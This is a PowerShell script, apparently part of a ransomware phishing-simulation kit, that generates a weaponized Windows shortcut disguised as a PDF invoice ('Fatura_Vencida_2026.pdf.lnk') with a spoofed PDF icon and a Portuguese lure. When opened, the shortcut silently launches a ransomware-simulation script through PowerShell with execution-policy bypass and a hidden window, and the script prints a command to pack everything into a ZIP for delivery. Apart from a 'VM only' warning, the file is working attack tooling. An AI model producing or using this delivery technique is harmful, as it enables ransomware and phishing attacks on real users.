# Package-Payload.ps1
# Generates weaponized delivery vectors for Phishing Simulation

Param(
    [string]$PayloadName = "Fatura_Vencida_2026.pdf.lnk",
    [string]$IconPath = "C:\Windows\System32\shell32.dll,70" # PDF-like icon in shell32
)

Write-Host "[Packaging] Generating Weaponized LNK..." -ForegroundColor Cyan

$WshShell = New-Object -ComObject WScript.Shell
$LnkPath = Join-Path (Get-Location) $PayloadName
$Shortcut = $WshShell.CreateShortcut($LnkPath)

# The command to execute the ransomware script silently
$MainScript = Join-Path (Get-Location) "RansSim-Pro.ps1"
$TargetDir = Join-Path (Get-Location) "TestFiles"

# Phishing command: PowerShell -ExecutionPolicy Bypass -WindowStyle Hidden -File .\RansSim-Pro.ps1 -TargetDir .\TestFiles
$Arguments = "-ExecutionPolicy Bypass -WindowStyle Hidden -File ""$MainScript"" -TargetDir ""$TargetDir"""

$Shortcut.TargetPath = "powershell.exe"
$Shortcut.Arguments = $Arguments
$Shortcut.WorkingDirectory = (Get-Location).Path
$Shortcut.IconLocation = $IconPath
$Shortcut.Description = "Seu documento está pronto para visualização."
$Shortcut.Save()

Write-Host "[Packaging] LNK Created: $LnkPath" -ForegroundColor Green
Write-Host "[Packaging] To complete the ZIP vector, run:" -ForegroundColor Yellow
Write-Host "Compress-Archive -Path $PayloadName, RansSim-Pro.ps1, Modules, Setup-Simulation.ps1 -DestinationPath Phishing_Simulation.zip"

Write-Host "`n[WARNING] DO NOT SEND THIS FILE OUTSIDE YOUR VM." -ForegroundColor Red
